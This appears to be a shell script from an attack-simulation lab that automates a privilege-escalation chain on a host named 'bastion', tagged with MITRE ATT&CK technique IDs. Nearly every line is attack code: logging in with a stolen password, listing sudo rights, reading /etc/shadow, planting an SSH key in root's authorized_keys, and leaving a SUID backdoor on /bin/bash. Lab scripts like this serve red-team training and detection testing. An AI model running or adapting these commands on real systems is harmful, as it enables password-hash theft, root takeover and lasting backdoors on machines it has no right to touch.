#!/bin/sh
# From a foothold on the bastion to root (T1078 -> T1548 -> T1003.008): break in, enumerate sudo,
# read the password hashes, then plant two forms of persistence.
STEP_TOTAL=5; . /lab/attacks/lib.sh
use_ip
step "Breaking in to the bastion with the stolen password"
guess bastion deploy
break_in bastion "id"
step "Enumerating sudo rights to find a path to root"
break_in bastion "sudo -n -l; id; groups"
step "Reading the password hashes with sudo"
break_in bastion "sudo /usr/bin/cat /etc/shadow > /dev/null; echo read-shadow"
step "Planting an SSH key for the attacker in root's account"
break_in bastion "sudo /bin/sh -c 'echo attacker-key >> /root/.ssh/authorized_keys'"
step "Leaving a SUID backdoor shell"
break_in bastion "sudo /bin/chmod u+s /bin/bash; ls -la /bin/bash"
say "root-level access and two backdoors on the bastion"
done_attack "privilege escalation finished"
